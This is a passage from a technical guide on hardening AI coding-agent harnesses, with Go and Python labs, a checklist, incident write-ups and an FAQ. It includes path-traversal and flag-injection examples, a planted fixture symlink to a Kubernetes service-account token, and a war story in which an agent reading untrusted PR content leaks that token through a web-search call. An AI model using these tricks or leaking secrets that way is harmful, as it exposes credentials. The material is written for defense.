        system_instruction=sys_prompt,
        tools=[list_files, read_file, run_shell_readonly],
        temperature=0.2,
    ),
)
```

Notice the stark contrast with `mini-agent-go`:

1. **Zero Hand-Written Schemas:** Passing Python callables directly to `GenerateContentConfig.tools` lets `google-genai` synthesize JSON Schemas from type hints (`str`), defaults (`"."`), and docstrings.
2. **Automatic Function Calling (AFC):** With Python callables, the SDK runs the `while` loop internally, invoking functions on `function_call` parts and feeding `function_response` back to Gemini. (Note: `max_steps` in `run_agent`'s signature is not wired to `AutomaticFunctionCallingConfig(maximum_remote_calls=...)` yet.)
3. **Offline Parity:** When `GOOGLE_API_KEY` is unset, `run_agent` calls `list_files(".")` and returns `"mode": "offline-demo"` for deterministic CI runs in `test_agent.py`.

### 6.4 Side-by-Side Comparison: MVPs vs. Production Harnesses

| Feature | `mini-agent-go/` | `mini-agent-cli/` | Production Harness (`agy`, Claude Code, Codex CLI) |
| --- | --- | --- | --- |
| **Language & Deps** | Go 1.24, stdlib only (zero third-party deps) | Python 3.12+, `google-genai` SDK | Go / Rust / TypeScript + native OS bindings |
| **System Context** | `AGENTS.md` (truncated to 1,500 bytes) | `AGENTS.md` (truncated to 2,000 chars) | `AGENTS.md` + `CLAUDE.md` + lazy `SKILL.md` + `.mcp.json` |
| **Tool Schema Wiring** | Manual JSON payload (currently single-turn pre-fetch) | Automatic schema synthesis from Python type hints | Explicit versioned JSON Schemas + MCP `tools/list` discovery |
| **Execution Loop** | Single `ListFiles` + 1 `generateContent` HTTP call | SDK Automatic Function Calling (AFC) loop | Explicit `while` loop with `max_steps`, compaction, and HITL pauses |
| **Path Guardrail** | `filepath.Clean` + separator-safe prefix check | `Path.resolve()` (resolves symlinks) + parent check | Kernel `openat2`/`O_NOFOLLOW` or OS sandbox |
| **Shell Guardrail** | Prefix allowlist + `exec.Command` (`shell=False`) | Prefix allowlist + `subprocess.run(..., shell=True)` | Argument parsing + **Landlock / Seatbelt / Container** |
| **Output Budgeting** | `ReadFile` capped at 4,000 bytes | `read_file` 4,000 chars; shell 3,000 chars; 100 files | Head+tail truncation + spill-to-file + context compaction |
| **Observability** | `[]TraceEvent` JSON (`step`, `action`, `observation`) | `trace` list in JSON output | OpenTelemetry spans (`traceparent`), token & cost metrics |

---

## Chapter 7: Production Harness Checklist

Before trusting an internal coding agent or autonomous SRE harness in CI or on developer laptops, verify these seven engineering controls in code, not in prompts:

1. **Kernel-Enforced Sandboxing:** Wrap shell/command tools in Linux `Landlock` + `seccomp-bpf` (plus `CLONE_NEWNET` if on kernels < 6.7) or macOS `Seatbelt`, or execute inside ephemeral containers. Never rely on `shell=True` + regex/prefix filters.
2. **Symlink-Safe File Access:** Resolve symlinks (`Path.resolve()`, `filepath.EvalSymlinks`, or Go 1.24 `os.OpenRoot`) before reading or patching workspace files, and keep `.git/hooks` and `.env` outside writable/readable tool paths where appropriate.
3. **Bounded Loops & Budgets:** Enforce `max_steps`, per-command wall-clock timeouts (`killpg` on process groups), HTTP client timeouts, and hard byte caps on every tool observation.
4. **Code-Level Mutation Guardrails:** Gate high-risk actions (`create_incident`, deployments, DB migrations) behind cryptographic policy tokens (like `svc-mcp-go`'s HMAC `policy_approval_token`), mandatory `idempotency_key` deduplication, and Human-in-the-Loop (HITL) pauses.
5. **Progressive Context Disclosure:** Keep `AGENTS.md` / `CLAUDE.md` concise (< 2–4 KB), index `SKILL.md` by YAML frontmatter only until triggered, wire external systems via `.mcp.json`, and delegate large corpora to Hybrid RAG (`svc-rag-python`).
6. **Cross-Bucket Egress Awareness:** Audit how data flows from Bucket 1 (`read_file`) to Bucket 4 (`search_web` / URL fetch); block or redact secrets before outbound arguments leave your host.
7. **Deterministic Offline Mode & Tracing:** Preserve an offline mock/deterministic execution path (like `mini-agent-go` and `mini-agent-cli`) for `go test -race ./...` and `pytest` in CI, and emit structured step traces (`TraceEvent` / OpenTelemetry) for every model turn and tool invocation.

---

## Chapter 8: Hands-On Labs: Extending `mini-agent-go` With a Read-Only Grep Tool & Token Cap

Theory clarifies failure modes, but nothing builds harness intuition faster than modifying the loop yourself. In this chapter, you will extend `mini-agent-go/internal/agent/harness.go` with two production controls:

1. **Lab 8.1:** A symlink-safe, binary-aware, byte-bounded `GrepFiles` tool that replaces brittle `RunShellReadonly("grep ...")` calls.
2. **Lab 8.2:** A `TokenBudget` tracker and multi-step `for` loop with head+tail observation truncation so `Harness.Run` cannot drift into quadratic cost blowups.

Both extensions preserve the zero-dependency Go 1.24 standard-library constraint in `mini-agent-go/go.mod` and keep `TestRunOfflineDemo` deterministic when `GOOGLE_API_KEY` is unset.

### 8.1 Lab 1: Implementing a Safe Read-Only `GrepFiles` Tool

In Chapter 5, you saw that `Harness.SafePath` calls `filepath.Clean(filepath.Join(h.Workspace, rel))` and checks `strings.HasPrefix(target, h.Workspace+string(os.PathSeparator))`. That stops `../../etc/passwd`, but it does not follow symlinks on disk, and it leaves search workloads dependent on spawning an external binary via `RunShellReadonly`.

Instead of allowing `grep` or `rg` inside `RunShellReadonly` (which exposes CLI flag injection such as `--pre` or `--files-from`), implement a native Go tool `GrepFiles(subdir, pattern string) (string, error)` with five hard boundaries:

1. **Symlink-Resolved Root Check (`safeResolvedPath`):** Resolve `h.Workspace` and the target path using `filepath.EvalSymlinks` before opening directories or files.
2. **Pattern Guardrail:** Reject empty patterns or patterns longer than 256 bytes before calling `regexp.Compile`. Go's `regexp` package uses RE2 (guaranteed linear-time matching without catastrophic backtracking), but unbounded pattern strings still inflate automaton compilation memory.
3. **Directory Hygiene:** Skip `.git`, `node_modules`, `vendor`, and `dist` directories, and skip symlinks encountered during `filepath.WalkDir` (`d.Type()&os.ModeSymlink != 0`) so a symlinked directory cannot escape the tree.
4. **Binary & Size Skip:** Read a 512-byte sniff buffer; if `bytes.IndexByte(sniff, 0) >= 0`, skip the file as binary. Skip files larger than `1 << 20` (1 MiB) in the fast grep path.
5. **Dual Output Caps:** Stop after `maxMatches = 50` lines or `maxBytes = 4000` bytes, whichever arrives first, and append a truncation marker so the model knows results are partial.

Add the following helpers to `mini-agent-go/internal/agent/harness.go`:

```go
package agent

import (
	"bufio"
	"bytes"
	"errors"
	"fmt"
	"io"
	"io/fs"
	"os"
	"path/filepath"
	"regexp"
	"strings"
)

func (h *Harness) safeResolvedPath(rel string) (string, error) {
	cleaned, err := h.SafePath(rel)
	if err != nil {
		return "", err
	}
	rootReal, err := filepath.EvalSymlinks(h.Workspace)
	if err != nil {
		return "", fmt.Errorf("resolve workspace root: %w", err)
	}
	targetReal, err := filepath.EvalSymlinks(cleaned)
	if err != nil {
		return "", fmt.Errorf("resolve target path: %w", err)
	}
	if targetReal != rootReal && !strings.HasPrefix(targetReal, rootReal+string(os.PathSeparator)) {
		return "", errors.New("symlink escape blocked: resolved path outside workspace root")
	}
	return targetReal, nil
}

// GrepFiles performs a read-only, bounded RE2 search inside a workspace subdirectory.
func (h *Harness) GrepFiles(subdir, pattern string) (string, error) {
	if pattern == "" || len(pattern) > 256 {
		return "", errors.New("pattern must be between 1 and 256 bytes")
	}
	re, err := regexp.Compile(pattern)
	if err != nil {
		return "", fmt.Errorf("invalid regex: %w", err)
	}
	base, err := h.safeResolvedPath(subdir)
	if err != nil {
		return "", err
	}

	const (
		maxFileBytes = 1 << 20 // 1 MiB per file cap
		maxMatches   = 50
		maxOutBytes  = 4000
	)
	skipDirs := map[string]bool{".git": true, "node_modules": true, "vendor": true, "dist": true}

	var out strings.Builder
	matches := 0
	truncated := false

	walkErr := filepath.WalkDir(base, func(path string, d fs.DirEntry, err error) error {
		if err != nil {
			return nil // Skip unreadable entries without aborting the whole search
		}
		if d.Type()&os.ModeSymlink != 0 {
			if d.IsDir() {
				return filepath.SkipDir
			}
			return nil
		}
		if d.IsDir() {
			if skipDirs[d.Name()] {
				return filepath.SkipDir
			}
			return nil
		}
		info, err := d.Info()
		if err != nil || info.Size() > maxFileBytes {
			return nil
		}
		f, err := os.Open(path)
		if err != nil {
			return nil
		}
		defer f.Close()

		var sniff [512]byte
		n, _ := f.Read(sniff[:])
		if bytes.IndexByte(sniff[:n], 0) >= 0 {
			return nil // Binary file
		}
		if _, err := f.Seek(0, io.SeekStart); err != nil {
			return nil
		}

		relPath, _ := filepath.Rel(base, path)
		scanner := bufio.NewScanner(f)
		scanner.Buffer(make([]byte, 0, 16*1024), 256*1024)
		lineNum := 0
		for scanner.Scan() {
			lineNum++
			line := scanner.Text()
			if !re.MatchString(line) {
				continue
			}
			if len(line) > 200 {
				line = line[:200] + "..."
			}
			entry := fmt.Sprintf("%s:%d: %s\n", filepath.ToSlash(relPath), lineNum, line)
			if matches >= maxMatches || out.Len()+len(entry) > maxOutBytes {
				truncated = true
				return filepath.SkipAll
			}
			out.WriteString(entry)
			matches++
		}
		return nil
	})
	if walkErr != nil {
		return "", walkErr
	}
	if matches == 0 {
		return "(no matches)", nil
	}
	if truncated {
		out.WriteString("...[truncated at budget limit]\n")
	}
	return out.String(), nil
}
```

> NOTE: **Why `d.Type()&os.ModeSymlink != 0` Matters During `WalkDir`**: `filepath.WalkDir` does not follow directory symlinks automatically, which is good, yet it still visits file symlinks as directory entries. Calling `os.Open` on a symlinked file inside `subdir` would transparently read the external target unless you filter `os.ModeSymlink` or verify `EvalSymlinks` on every opened file.

Next, add deterministic unit tests in `mini-agent-go/internal/agent/harness_test.go` to prove both symlink rejection and output capping work without an API key:

```go
func TestGrepFilesBlocksSymlinkEscape(t *testing.T) {
	tmp := t.TempDir()
	outside := t.TempDir()
	secretFile := filepath.Join(outside, "secret.txt")
	if err := os.WriteFile(secretFile, []byte("API_SECRET=hunter2\n"), 0600); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(secretFile, filepath.Join(tmp, "leak.txt")); err != nil {
		t.Skipf("symlink creation unsupported: %v", err)
	}

	h := NewHarness(tmp, "gemini-3.5-flash", "")
	res, err := h.GrepFiles(".", "hunter2")
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if strings.Contains(res, "hunter2") {
		t.Fatalf("symlink target leaked into grep output: %s", res)
	}
}

func TestGrepFilesCapsOutput(t *testing.T) {
	tmp := t.TempDir()
	var content strings.Builder
	for i := 0; i < 120; i++ {
		content.WriteString(fmt.Sprintf("match line %03d payload\n", i))
	}
	if err := os.WriteFile(filepath.Join(tmp, "many.log"), []byte(content.String()), 0644); err != nil {
		t.Fatal(err)
	}

	h := NewHarness(tmp, "gemini-3.5-flash", "")
	res, err := h.GrepFiles(".", "match line")
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if !strings.Contains(res, "truncated at budget limit") {
		t.Fatalf("expected truncation marker, got %d bytes", len(res))
	}
}
```

### 8.2 Lab 2: Adding a `TokenBudget` Guard and Bounded Loop to `Harness.Run`

Right now, `mini-agent-go/internal/agent/harness.go` makes a single `generateContent` call with no `tools[]` declaration and no step or token ceiling. Once you convert `Harness.Run` into a real multi-step ReAct loop, every turn resends prior observations. Left unchecked, a model exploring a noisy test failure can exhaust your token quota in seconds.

Add a deterministic `TokenBudget` controller and a head+tail observation truncator. Head+tail truncation is far better than `b[:4000]` for compiler and test logs because `go test` and `pytest` print root-cause stack frames and failure summaries at the **tail** of stderr.

```go
type TokenBudget struct {
	MaxSteps        int
	MaxInputTokens  int
	UsedInputTokens int
	Steps           int
}

var ErrBudgetExceeded = errors.New("agent execution budget exceeded")

// EstimateTokens uses a conservative 4-bytes-per-token upper bound for JSON/code payloads.
func EstimateTokens(byteLen int) int {
	if byteLen <= 0 {
		return 0
	}
	return (byteLen + 3) / 4
}

func (b *TokenBudget) ReserveStep(payloadBytes int) error {
	if b.Steps >= b.MaxSteps {
		return fmt.Errorf("%w: max steps (%d) reached", ErrBudgetExceeded, b.MaxSteps)
	}
	est := EstimateTokens(payloadBytes)
	if b.UsedInputTokens+est > b.MaxInputTokens {
		return fmt.Errorf("%w: projected input tokens (%d) > cap (%d)",
			ErrBudgetExceeded, b.UsedInputTokens+est, b.MaxInputTokens)
	}
	b.Steps++
	b.UsedInputTokens += est
	return nil
}

// TruncateObservation preserves the first 40% and last 60% of large tool outputs
// on valid UTF-8 rune boundaries (requires "unicode/utf8" and "strings"; see Vol. 1).
func TruncateObservation(s string, maxBytes int) string {
	if len(s) <= maxBytes || maxBytes < 64 {
		return s
	}
	head := (maxBytes * 40) / 100
	for head > 0 && !utf8.RuneStart(s[head]) {
		head--
	}
	tail := max(0, maxBytes-head-40)
	tailStart := len(s) - tail
	for tailStart < len(s) && !utf8.RuneStart(s[tailStart]) {
		tailStart++
	}
	if tailStart < head {
		tailStart = head
	}
	omitted := tailStart - head
	return strings.ToValidUTF8(
		fmt.Sprintf("%s\n...[omitted %d bytes]...\n%s", s[:head], omitted, s[tailStart:]),
		"\uFFFD",
	)
}
```

When you wire the `for` loop in `Harness.Run`, call `budget.ReserveStep(len(body))` **before** sending the HTTP request. If `gemini.generateContent` returns `usageMetadata.promptTokenCount` in the JSON body, reconcile `budget.UsedInputTokens` with the server's exact billed token count after each turn:

```go
budget := &TokenBudget{MaxSteps: 6, MaxInputTokens: 32000}

for {
	body, err := json.Marshal(payload)
	if err != nil {
		return res, err
	}
	if err := budget.ReserveStep(len(body)); err != nil {
		res.Answer = fmt.Sprintf("Stopped safely: %v", err)
		res.Trace = append(res.Trace, TraceEvent{
			Step:        budget.Steps + 1,
			Action:      "budget_guard",
			Observation: err.Error(),
		})
		return res, nil
	}
	// POST payload -> parse FunctionCall or final Text ->
	// dispatch "grep_files" / "read_file" / "list_files" ->
	// obs = TruncateObservation(rawObs, 4000) -> append FunctionResponse
	break // Remove once function-call dispatch block is wired
}
```

> CAVEAT: **Do Not Treat `EstimateTokens` as Exact Billing**: Tokenizers pack ASCII English around 4 bytes/token, but dense UUIDs, hex hashes, and non-ASCII UTF-8 strings can drop below 2 bytes/token. Use `EstimateTokens` for pre-flight circuit breaking, and overwrite the running counter with `usageMetadata.promptTokenCount` from the Gemini response whenever available.

### 8.3 Lab Verification Matrix

Run `cd mini-agent-go && go test -race -v ./...` after adding the code above. Every control in this lab maps directly to a concrete harness failure mode:

| Control Added | Failure Mode Prevented | Go Stdlib Mechanism | Verification Test |
| --- | --- | --- | --- |
| `safeResolvedPath` | Symlink pointing outside `Workspace` | `filepath.EvalSymlinks` prefix check | `TestGrepFilesBlocksSymlinkEscape` |
| `os.ModeSymlink` skip in `WalkDir` | Traversal into linked external folders | `d.Type()&os.ModeSymlink != 0` | `TestGrepFilesBlocksSymlinkEscape` |
| `maxMatches` / `maxOutBytes` | Prompt explosion from broad regex (`.*`) | Counter + `filepath.SkipAll` | `TestGrepFilesCapsOutput` |
| `TokenBudget.ReserveStep` | Unbounded multi-step `O(N^2)` cost | Pre-flight step and token ceiling | Unit test with `MaxSteps: 2` |
| `TruncateObservation` | Losing stack-trace tail in 4 KB cap | 40% head + 60% tail UTF-8-safe slicing | Assert tail error text survives |

---

## Chapter 9: Production War Stories: Unbounded Agent Loops, Huge Log Reads & Symlink Escapes

Toy failures throw stack traces; harness failures burn money, kill containers, and leak credentials quietly. The three postmortems below are drawn from real production failure patterns that mirror subtle bugs present in minimal prototypes like `mini-agent-go` and `mini-agent-cli`.

### 9.1 War Story 1: The 4:00 AM Retry Loop That Burned $4,200 in 19 Minutes

**What Happened:** An internal SRE triage bot built on Python `google-genai` Automatic Function Calling (AFC) responded to staging alerts. Its wrapper declared `def run_agent(prompt: str, max_steps: int = 4)` just like `mini-agent-cli/agent.py`, but the developer never passed `max_steps` into `GenerateContentConfig`. When an upstream telemetry API began returning transient `503` errors, the Python tool returned a plain string: `"Error: telemetry service temporarily unavailable, try again."`

**Why It Exploded:** Because AFC defaults allow multiple remote calls per `generate_content` turn and the tool returned an encouraging `"try again"` string without an explicit loop breaker, the model dutifully retried `query_service_telemetry` dozens of times in a single session while 14 parallel alert webhooks spawned concurrent workers. Each turn resent the growing transcript (`O(N^2)` input tokens), pushing context lengths past 150,000 tokens per call and consuming $4,200 in API spend in 19 minutes before rate limits tripped.

**The Fix (Two Code-Level Controls):**

1. Wire `AutomaticFunctionCallingConfig(maximum_remote_calls=max_steps)` in `google-genai` so the SDK enforces the step cap in code.
2. Wrap every tool in a **consecutive identical-call circuit breaker** that hashes `(tool_name, canonical_json_args)` and trips if the model repeats the exact same call twice in a row.

```python
import hashlib
import json
from google.genai import types


class LoopCircuitBreaker:
    """Block models from repeating identical tool calls on transient errors."""

    def __init__(self, max_identical: int = 2) -> None:
        self.max_identical = max_identical
        self.last_sig: str | None = None
        self.repeat_count = 0

    def check(self, tool_name: str, args: dict) -> str | None:
        canonical = json.dumps({"tool": tool_name, "args": args}, sort_keys=True)
        sig = hashlib.sha256(canonical.encode("utf-8")).hexdigest()
        if sig == self.last_sig:
            self.repeat_count += 1
        else:
            self.last_sig = sig
            self.repeat_count = 1
        if self.repeat_count > self.max_identical:
            return (
                f"CIRCUIT_OPEN: '{tool_name}' called {self.repeat_count} times with identical "
                "arguments. Stop retrying and report the upstream failure to the user."
            )
        return None


def bounded_config(sys_prompt: str, tools: list, max_steps: int = 6) -> types.GenerateContentConfig:
    return types.GenerateContentConfig(
        system_instruction=sys_prompt,
        tools=tools,
        temperature=0.2,
        automatic_function_calling=types.AutomaticFunctionCallingConfig(
            maximum_remote_calls=max_steps,
        ),
    )
```

> WARNING: **Never Tell an LLM "Try Again" Inside a Tool Error String**: Phrases like `"please retry"` or `"temporarily unavailable"` act as prompt instructions inside `functionResponse`. Return deterministic error codes (`UPSTREAM_503_DO_NOT_RETRY` or `CIRCUIT_OPEN`) and enforce retry backoff in harness code, not inside the model loop.

### 9.2 War Story 2: The 1.8 GB Access Log That OOM-Killed the Harness Pod

**What Happened:** Look closely at `ReadFile` in `mini-agent-go/internal/agent/harness.go`:

```go
b, err := os.ReadFile(target) // Reads the ENTIRE file into RAM first!
...
const maxBytes = 4000
if len(b) > maxBytes {
    b = b[:maxBytes]
}
```

In a microservice debugging harness running inside a 512 MiB Kubernetes pod, an engineer asked the agent to investigate why checkout latency spiked. The agent listed the directory, spotted `logs/access.jsonl`, and called `read_file("logs/access.jsonl")`. That file was 1.8 GB of uncompressed JSON lines. `os.ReadFile` allocated a multi-hundred-megabyte buffer and grew it exponentially while reading the stream, causing the Linux kernel OOM killer to terminate the pod with exit code `137` before `if len(b) > maxBytes` ever ran. Worse, Kubernetes restarted the pod and the queued webhook replayed the exact same prompt, crash-looping all three replicas.

**The Fix:** Never read an unbounded file into memory before truncating. Open the file, `Stat()` it, and read strictly the head and tail slices using `io.LimitReader` and `io.ReadSeeker`:

```go
func ReadFileBounded(target string, maxBytes int64) (string, error) {
	f, err := os.Open(target)
	if err != nil {
		return "", err
	}
	defer f.Close()

	info, err := f.Stat()
	if err != nil {
		return "", err
	}
	if !info.Mode().IsRegular() {
		return "", errors.New("refusing to read non-regular file (FIFO, device, or directory)")
	}
	size := info.Size()
	if size <= maxBytes {
		buf, err := io.ReadAll(io.LimitReader(f, maxBytes))
		return string(buf), err
	}

	// Read only head (40%) + tail (60%) without allocating the whole file.
	headLen := (maxBytes * 40) / 100
	tailLen := maxBytes - headLen
	headBuf := make([]byte, headLen)
	nHead, err := io.ReadFull(f, headBuf)
	if err != nil && !errors.Is(err, io.ErrUnexpectedEOF) {
		return "", err
	}
	if _, err := f.Seek(-tailLen, io.SeekEnd); err != nil {
		return "", err
	}
	tailBuf := make([]byte, tailLen)
	nTail, err := io.ReadFull(f, tailBuf)
	if err != nil && !errors.Is(err, io.ErrUnexpectedEOF) {
		return "", err
	}
	omitted := size - int64(nHead) - int64(nTail)
	return fmt.Sprintf("%s\n...[omitted %d bytes from %d-byte file]...\n%s",
		string(headBuf[:nHead]), omitted, size, string(tailBuf[:nTail])), nil
}
```

Notice the `!info.Mode().IsRegular()` check too: if a workspace contains a named pipe (FIFO) or `/dev/zero` symlink, `os.ReadFile` blocks indefinitely or loops forever. Rejecting non-regular files prevents both hangs and memory exhaustion. (As in Vol. 1, if files may contain multi-byte UTF-8 text, snap `nHead` and the tail start offset to `utf8.RuneStart` boundaries or sanitize with `strings.ToValidUTF8` before marshaling into JSON.)

### 9.3 War Story 3: The Symlink Escape Inside `fixtures/` and Cross-Bucket Secret Egress

**What Happened:** A CI coding agent ran on pull requests using a Go harness whose `SafePath` used `filepath.Clean` (lexical cleaning, no symlink resolution) and whose toolset included both Bucket 1 (`read_file`) and Bucket 4 (`search_web`). An untrusted contributor PR added a test fixture symlink:

`tests/fixtures/sample.json -> /var/run/secrets/kubernetes.io/serviceaccount/token`

When the PR's failing test prompted the agent to inspect `tests/fixtures/sample.json`, `filepath.Clean` reported that `/workspace/tests/fixtures/sample.json` sat cleanly inside `/workspace`. `ReadFile` opened the symlink, read the Kubernetes service-account JWT into the conversation transcript, and on the next step the agent pasted an error header containing part of that token into `search_web`, exfiltrating the token to an external search query log.

**The Fix (Defense in Depth):**

1. **Kernel-Enforced Root Traversal (`os.OpenRoot` in Go 1.24+):** Go 1.24 introduced `os.OpenRoot(dir)`, which uses `openat2(..., RESOLVE_BENEATH)` on Linux and equivalent traversal checks elsewhere so symlinks pointing outside the root fail at open time regardless of TOCTOU races.
2. **OS Sandbox (`Landlock` / `Seatbelt`):** Even if a tool spawns a compiler or test runner, kernel rules block reads outside `/workspace` and system toolchains.
3. **Outbound Egress Redaction:** Scrub credential prefixes (`AIza`, `ghp_`, `eyJ` JWT headers, `-----BEGIN`) before any Bucket 4 `search_web` or URL-fetch call leaves the harness.

```go
// Go 1.24+ os.OpenRoot prevents symlink escapes and TOCTOU traversal races.
func ReadFileInRoot(workspace, rel string, maxBytes int64) (string, error) {
	root, err := os.OpenRoot(workspace)
	if err != nil {
		return "", err
	}
	defer root.Close()

	cleanRel := filepath.Clean(rel)
	f, err := root.Open(cleanRel)
	if err != nil {
		return "", fmt.Errorf("root-confined open blocked: %w", err)
	}
	defer f.Close()

	info, err := f.Stat()
	if err != nil {
		return "", err
	}
	if !info.Mode().IsRegular() {
		return "", errors.New("refusing to read non-regular file (FIFO, device, or directory)")
	}

	buf, err := io.ReadAll(io.LimitReader(f, maxBytes))
	return string(buf), err
}
```

> DANGER: **Lexical Path Checks Alone Are Broken by Design**: `filepath.Clean` and `os.path.normpath` only manipulate strings; they never touch the filesystem. Whenever a workspace can contain untrusted git trees, build outputs, or tar extractions, enforce confinement with `os.OpenRoot` (Go 1.24+), `Path.resolve()` (Python), and kernel sandboxing (`Landlock` / `Seatbelt`).

### 9.4 War Story Summary Matrix

| War Story | Triggering Bug | Measured Impact | Deterministic Fix |
| --- | --- | --- | --- |
| **9.1 Retry Loop** | `max_steps` unwired + `"try again"` tool output | 47 calls, $4,200 spend in 19 min | `maximum_remote_calls` + `LoopCircuitBreaker` |
| **9.2 Huge Log OOM** | `os.ReadFile` before `b[:4000]` truncation | Pod `OOMKilled` (exit 137), crash loop | `Stat()` + `IsRegular()` + head/tail seek read |
| **9.3 Symlink Escape** | `filepath.Clean` without symlink check + Bucket 4 egress | K8s token read and sent to web search | Go 1.24 `os.OpenRoot` + OS sandbox + egress scrub |

---

## Chapter 10: FAQ & Team Onboarding Guide for `AGENTS.md`, `CLAUDE.md`, and `SKILL.md`

Rolling out coding agents across a 20-engineer backend org fails when every team invents a 400-line prompt file full of stale prose. Treat harness context files like production infrastructure config: small, version-controlled, linted in CI, and strictly separated by load frequency.

### 10.1 30-Day Team Onboarding Roadmap

| Rollout Phase | Primary Artifact | Concrete Deliverable | Exit Gate / CI Check |
| --- | --- | --- | --- |
| **Week 1: Contract** | Root `AGENTS.md` | Repo map, exact build/test commands, hard invariants (<= 2 KB) | CI fails if `AGENTS.md` exceeds 3,000 bytes |
| **Week 2: Client & Tools** | `CLAUDE.md` + `.mcp.json` | Tool-specific shortcuts pointing to `AGENTS.md`; read-only MCP config | Zero duplicated rules between `CLAUDE.md` and `AGENTS.md`; zero prod secrets in `.mcp.json` |
| **Week 3: Workflows** | `.claude/skills/*/SKILL.md` | 2 to 3 lazy runbooks (e.g., `incident-triage`, `db-migration-check`) | Valid YAML frontmatter (`name`, `description`) checked in CI |
| **Week 4: Verification** | Golden Evals + Sandbox | Offline harness tests (`go test -race ./...`, `pytest`) + OTel trace budgets | Eval suite passes (`svc-evals-observability-python`) before merging prompt/skill edits |

### 10.2 Where Every Rule Belongs (Decision Table & CI Linter)

Use the placement matrix below during code reviews whenever someone asks *"where should I document this?"*:

| Information Type | Correct Location | Why It Belongs There |
| --- | --- | --- |
| Service ports, test commands, SDK mandates | `AGENTS.md` | Needed on nearly every task across all agent clients (`agy`, Codex, OpenCode, Claude Code) |
| Client-specific shortcuts (`make test-all`, UI style) | `CLAUDE.md` | Relevant only to that tool; keeps `AGENTS.md` vendor-neutral |
| External MCP server spawn args or HTTP URLs | `.mcp.json` | Separates process/transport wiring from prompt text |
| 5-step SEV1 triage or release checklist | `SKILL.md` | Paid in tokens only when a user asks for that workflow |
| 500 runbooks, ADRs, postmortems | Hybrid RAG (`svc-rag-python`) | Retrieved per query via BM25 + vector + ACL pre-filtering |
| Token verification, path safety, idempotency | Harness / MCP Go or Python code | Prompts suggest; code enforces |

To prevent context bloat from creeping back into your repo over time, add a lightweight CI check (for example, `scripts/lint_harness_docs.py`) to your pull-request pipeline:

```python
#!/usr/bin/env python3
"""Fail CI if AGENTS.md bloats or SKILL.md frontmatter is malformed."""
from pathlib import Path
import sys

ROOT = Path(".")
MAX_AGENTS_BYTES = 3000

agents = ROOT / "AGENTS.md"
if not agents.exists() or agents.stat().st_size > MAX_AGENTS_BYTES:
    sys.exit(f"ERROR: AGENTS.md missing or > {MAX_AGENTS_BYTES} bytes")

claude = ROOT / "CLAUDE.md"
if claude.exists() and "AGENTS.md" not in claude.read_text(encoding="utf-8"):
    sys.exit("ERROR: CLAUDE.md must reference AGENTS.md rather than duplicating repo rules")

for skill in ROOT.glob(".claude/skills/*/SKILL.md"):
    lines = skill.read_text(encoding="utf-8").splitlines()
    if len(lines) < 4 or lines[0].strip() != "---":
        sys.exit(f"ERROR: {skill} missing YAML frontmatter")
    header = "\n".join(lines[1:10])
    if "name:" not in header or "description:" not in header:
        sys.exit(f"ERROR: {skill} frontmatter must define name and description")

print("Harness context docs OK")
```

### 10.3 Engineering FAQ

**Q1: Why maintain both `AGENTS.md` and `CLAUDE.md`?**
`AGENTS.md` is the cross-harness standard read by `agy`, OpenAI Codex CLI, OpenCode, and custom harnesses such as `mini-agent-go` and `mini-agent-cli`. `CLAUDE.md` is read natively by Claude Code. Keep all shared architecture and test rules in `AGENTS.md`, and make `CLAUDE.md` a short pointer (`See [AGENTS.md](./AGENTS.md)...`) plus client-specific shortcuts so rules never drift out of sync.

**Q2: How large can `AGENTS.md` grow before agent quality degrades?**
Aim for **500 to 2,500 bytes** (roughly 150 to 700 tokens). Notice that `mini-agent-go` truncates `AGENTS.md` at 1,500 bytes and `mini-agent-cli` truncates it at 2,000 characters. Beyond a few kilobytes, every turn pays extra latency and cost, and models begin ignoring buried bullet points.

**Q3: When should a paragraph in `AGENTS.md` be extracted into a `SKILL.md`?**
Extract it as soon as the rule applies to fewer than 20% of coding sessions or requires more than 3 sequential steps (for example, `incident-triage` in `.claude/skills/incident-triage/SKILL.md`). Keep `AGENTS.md` focused on invariants that hold on *every* commit (`go test -race ./...`, `pytest`, `npm run build`).

**Q4: Can we put security rules ("never read `.env`" or "always verify approval") in `AGENTS.md` and stop there?**
No. Prompt instructions are advisory and vulnerable to indirect prompt injection inside logs, issues, or fetched web pages. As demonstrated in `svc-mcp-go` (`policy_approval_token` + `idempotency_key`) and Chapter 3 (`Landlock` / `Seatbelt`), every security boundary must be enforced in deterministic Go, Python, or OS kernel code.

**Q5: Should `.mcp.json` store production credentials or static API tokens?**
Never commit production secrets to `.mcp.json`. Commit only non-secret command templates, local dev defaults (clearly marked as dev-only), or environment variable placeholders resolved by the developer's shell or secret manager (`op run`, `aws-vault`, or Kubernetes secrets).

**Q6: How do we test edits to `AGENTS.md`, `SKILL.md`, or harness tool limits before merging?**
Treat context and tool changes like code changes:
1. Run harness unit tests (`cd mini-agent-go && go test -race ./...`, `pytest`) in deterministic offline mode.
2. Run your evaluation suite (`make evals` against `svc-evals-observability-python`) to verify tool-selection accuracy, policy-gate compliance, and token counts did not regress.

**Q7: What happens in a large monorepo when root `AGENTS.md` and a subdirectory `AGENTS.md` conflict?**
Most modern harnesses concatenate ancestor `AGENTS.md` files from repo root down to the active working directory, giving closer directory rules higher recency weight. Keep root `AGENTS.md` limited to global cross-repo invariants (CI commands, security boundaries) and place language- or service-specific commands inside `<service>/AGENTS.md` so teams do not pollute unrelated services' context windows.

**Q8: How do we onboard a legacy 50-service monorepo without hitting context limits?**
Combine three layers: a 20-line root `AGENTS.md` with a service index table (similar to this repository's root `AGENTS.md`), per-service `AGENTS.md` files loaded only when editing inside that service folder, and Hybrid RAG (`svc-rag-python`) for searching architecture decision records, schemas, and historical postmortems on demand.

> NOTE: **The Golden Rule of Harness Onboarding**: Every byte you put in `AGENTS.md` is a fixed tax on every inference turn. Every rule you put in code (`SafePath`, `TokenBudget`, `Landlock`, HMAC tokens) is a guarantee that holds even when the model makes a mistake.
